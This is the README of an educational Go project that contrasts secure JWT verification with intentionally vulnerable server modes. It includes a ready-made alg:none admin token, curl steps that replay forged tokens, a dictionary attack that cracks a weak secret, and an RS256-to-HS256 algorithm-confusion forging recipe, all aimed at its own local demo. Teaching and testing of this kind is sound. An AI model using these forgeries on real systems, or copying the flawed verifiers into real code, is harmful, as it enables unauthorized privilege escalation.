# JWT Security Demo

A Go web application for demonstrating how JSON Web Tokens (JWTs) work, how
common implementation mistakes allow privilege escalation, and how secure
verification prevents those attacks.

The project compares three server modes: a **secure** HS256 implementation, an
intentionally **vulnerable** implementation, and an **algorithm-confusion**
mode that demonstrates an `RS256 → HS256` public-key attack. It includes a
browser demo, a command-line walkthrough, automated tests, and a full project
report.

## Introduction

JWTs are widely used for stateless authentication. A server signs a token
containing claims such as `username` and `role`, and later verifies the
signature before trusting those claims. The cryptographic primitives can be
sound while the verifier logic is fatally flawed if it trusts attacker-controlled
header fields, uses a weak secret, or skips required claim checks.

This project implements a small login API with two users and protects an
`/api/profile` endpoint and an admin-only `/api/admin` endpoint. By running the
same API in different modes, you can see a normal `student` user become `admin`
through JWT implementation bugs, then see the same attempts rejected by the
secure implementation.

## What This Project Demonstrates

- Accepting unsigned tokens with `alg: none`
- Signing tokens with a weak, guessable HMAC secret
- Failing to validate token expiration
- Algorithm confusion: forging an `HS256` token using an RSA public key as the HMAC secret
- Secure HS256 verification with algorithm pinning and full claim validation

## How It Works

1. The client sends credentials to `POST /api/login`.
2. The server validates the credentials and issues a signed JWT.
3. The client sends the token in `Authorization: Bearer <token>`.
4. Middleware verifies the token according to the active server mode and stores the verified identity in the request context.
5. `/api/admin` checks that the verified role is `admin`.

The tokens are signed, not encrypted. Anyone can read the Base64URL payload;
security depends on the signature and correct verification.

### System Architecture

```mermaid
%%{init: {"flowchart": {"useMaxWidth": true}}}%%
flowchart TB
  C["Browser / curl / Python"] --> S["Go server<br/>cmd/server/main.go"]
  S --> R["ServeMux"]
  R --> L["POST /api/login"]
  R --> A["/api/profile<br/>/api/admin"]
  R --> P["GET /api/pubkey<br/>(confusion mode)"]
  L --> I["handler.API<br/>Issue token by mode"]
  A --> M["RequireToken<br/>verify by mode"]
  P --> K["Public key PEM"]
```

### Server Modes

| Mode | Signing | Verification behavior |
| --- | --- | --- |
| `secure` (default) | HS256 with a ≥32-byte secret | Pins HS256 and validates signature, issuer, audience, expiry, issued-at, username, and role |
| `vulnerable` | Weak HS256 secret `"secret"` | Accepts `alg: none`, weak HS256, and ignores expiration |
| `confusion` | RS256 with an RSA keypair | Trusts the token `alg` header; `HS256` tokens are verified using the RSA public key PEM as the HMAC secret |

### Demo Users

| Username | Password | Role |
| --- | --- | --- |
| `student` | value of `DEMO_PASSWORD` | `user` |
| `admin` | value of `ADMIN_PASSWORD` | `admin` |

## Project Structure

```text
cmd/server/main.go                  HTTP server and mode selection
internal/handler/                   Login, profile, admin, and public-key handlers
internal/middleware/                Bearer token check and verifier routing
internal/token/token.go             Secure HS256 issue/validate and shared helpers
internal/token/vuln.go              Intentionally vulnerable verifier
internal/token/algconfusion.go      RSA keypair, RS256, and confusion attack/fix
internal/token/*_test.go            Automated tests
web/                                Browser demo client
forge_confusion.py                  Python script for the confusion attack
forge_vulnerable.py                 Python script for alg:none token or weak-secret cracking + forging
demo.md                             Step-by-step live demo guide
docs/JWT Security Report.md         Full cryptography project report
```

## Requirements

- Go 1.27 or newer (`go.mod` specifies Go 1.27.4)
- Python 3 (standard library only, for `forge_confusion.py` and `forge_vulnerable.py`)
- `curl` and a browser for the demo

Main Go dependency:

- `github.com/golang-jwt/jwt/v5 v5.3.0`

## Installation

```sh
git clone https://github.com/MySlongVeryLong/Cryptography_final_project.git
cd Cryptography_final_project
go mod download
```

Verify the project builds and tests pass:

```sh
go test ./...
```

## Usage

Run each server from the repository root. The `env` command form works in
fish, bash, and zsh.

```sh
# Secure mode — http://localhost:8080
env DEMO_PASSWORD=demo ADMIN_PASSWORD=admin-pass JWT_SECRET=demo-only-secret-at-least-32-bytes-long ADDR=:8080 go run ./cmd/server

# Vulnerable mode — http://localhost:8081
env MODE=vulnerable DEMO_PASSWORD=demo ADMIN_PASSWORD=admin-pass ADDR=:8081 go run ./cmd/server

# Algorithm-confusion mode — http://localhost:8082
env MODE=confusion DEMO_PASSWORD=demo ADMIN_PASSWORD=admin-pass ADDR=:8082 go run ./cmd/server
```

In secure mode, `JWT_SECRET` is required and must be at least 32 bytes. The
other modes do not require it.

### Example Login

```sh
curl -s -X POST http://localhost:8080/api/login \
  -H 'Content-Type: application/json' \
  -d '{"username":"student","password":"demo"}'
```

Response:

```json
{"token":"<JWT>"}
```

Use the token:

```sh
curl -s http://localhost:8080/api/profile \
  -H "Authorization: Bearer <token>"
```

## Demo Guide

Three different forged tokens are used in this demo. They come from different places:

| Forged token | Where it comes from | Why it works |
| --- | --- | --- |
| `alg: none` admin token | Attacker crafts it manually with an empty signature | Vulnerable mode trusts `alg: none` and requires no signature |
| Weak-secret admin token | Attacker captures a normal `student` token, brute-forces the weak HMAC secret offline, then signs an admin token | Vulnerable mode uses the guessable secret `secret` and ignores expiration |
| Confusion admin token | Generated at runtime by `forge_confusion.py` from `/api/pubkey` | Verifier trusts `alg: HS256` and uses the RSA public key PEM as the HMAC secret |

None of the forged admin tokens are returned by `/api/login`. For the weak-secret
attack, `/api/login` provides a normal `student` token that leaks enough
information to crack the secret offline.

### Demo 1: Vulnerable mode (`alg: none` + weak-secret brute force)

Start vulnerable mode on port `8081`.

#### Attack A: forge an `alg: none` admin token

No secret is needed. Create a header with `alg: none`, an admin payload, and
leave the signature empty:

```text
header  = base64url({"alg":"none","typ":"JWT"})
payload = base64url({"username":"student","role":"admin"})
token   = header + "." + payload + "."
```

Generate it with the script if you do not want to encode manually:

```fish
set NONE (python3 forge_vulnerable.py none)
```

Open `http://localhost:8081`, log in as `student` / `demo`, then run this in the
browser console:

```js
token = "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6InN0dWRlbnQiLCJyb2xlIjoiYWRtaW4ifQ.";
document.getElementById("profileBtn").click();
```

Click **Admin panel**: vulnerable mode accepts the unsigned admin token and
returns `200 {"message":"admin panel","username":"student"}`. The same
token on secure mode returns `401`.

#### Attack B: brute-force the weak secret, then forge an admin token

**Step 1 — Log in as `student` and capture the normal token:**

Use short lines so terminal paste/wrapping cannot break the command:

```fish
set URL http://localhost:8081
set DATA '{"username":"student","password":"demo"}'
curl -s -XPOST $URL/api/login -H 'Content-Type: application/json' -d $DATA > /tmp/login.json
set TOKEN (python3 -c 'import json;print(json.load(open("/tmp/login.json"))["token"])')
echo $TOKEN
curl -i $URL/api/admin -H "Authorization: Bearer $TOKEN"
# 403 forbidden: the normal student token is not admin
```

**Step 2 — Crack the HMAC secret offline:**

For HS256, `signature = HMAC-SHA256(secret, header + "." + payload)`. The
attacker takes the valid `student` token and tries candidate secrets from a
wordlist, recomputing the HMAC and comparing it with the token signature. When a
candidate matches, the attacker has recovered the secret — here the weak secret
`secret`. No further server requests are needed for this step.

**Step 3 — Crack the weak secret and forge an admin token:**

```fish
set FORGED (python3 forge_vulnerable.py $TOKEN)
# prints to terminal: recovered secret: secret
```

The script performs the dictionary attack offline, prints the recovered secret,
and outputs the forged admin token into `FORGED`. It signs payload
`{"username":"student","role":"admin","exp":1}` with the recovered secret.
The `exp` is in the past, but vulnerable mode ignores `exp` as well.

**Step 4 — Replay the forged admin token:**

```fish
curl -s localhost:8081/api/admin -H "Authorization: Bearer $FORGED"
# {"message":"admin panel","username":"student"}  -> 200
```

In bash/zsh, use `TOKEN=$(...)` and `FORGED=$(...)` instead of `set`. The same
forged token is rejected by secure mode with `401`.

### Demo 2: Algorithm confusion (`RS256 → HS256`)

Start confusion mode on port `8082`.

**Step 1 — Normal login (optional starting point):** log in as `student` /
`demo` and confirm `/api/admin` returns `403`. That token is the server's
normal user token; it is not the forged token.

**Step 2 — Fetch the server's public key:**

```fish
curl -s localhost:8082/api/pubkey -o public.pem
```

**Step 3 — Generate the forged admin token:**

The RSA keypair is generated fresh when the server starts, so the forged token
cannot be a fixed string in this README. `forge_confusion.py` creates it at
runtime using only `public.pem`:

```fish
set FORGED (python3 forge_confusion.py public.pem)
```

In bash/zsh, use `FORGED=$(python3 forge_confusion.py public.pem)` instead.

What the script does:

```text
header  = base64url({"alg":"HS256","typ":"JWT"})
payload = base64url({"username":"student","role":"admin"})
input   = header + "." + payload
sig     = base64url(HMAC-SHA256(key=public.pem bytes, message=input))
token   = input + "." + sig
```

It prints the new token; the shell stores it in `FORGED`. The forged token is
not obtained from `/api/login` — it is created locally from the public key.

**Step 4 — Replay the forged token:**

```fish
curl -s localhost:8082/api/admin -H "Authorization: Bearer $FORGED"
```

Expected: `200 {"message":"admin panel","username":"student"}`.

The vulnerability works because the verifier trusts the token's `alg` header.
When the header says `HS256`, it reuses the exact RSA public-key PEM bytes as
the HMAC secret. The attacker has those public bytes, so they can compute the
same signature without the private key. The fix, `ValidateRS256Strict`, pins
the expected algorithm to `RS256`.

See [demo.md](demo.md) for the complete walkthrough and
[docs/JWT Security Report.md](<docs/JWT Security Report.md>) for the cryptography report.

## Testing

```sh
go test ./... -v
go vet ./...
```

The test suite includes 13 tests covering secure token validation, `alg: none`,
weak-secret forgery, expiration, modified signatures, algorithm confusion, and
HTTP handler behavior.

## Security Notice

The `vulnerable` and `confusion` modes are intentionally insecure and exist only
for education. Never deploy them. The demo uses environment-provided credentials
and an ephemeral RSA keypair, and does not include TLS, persistence, or key
rotation.
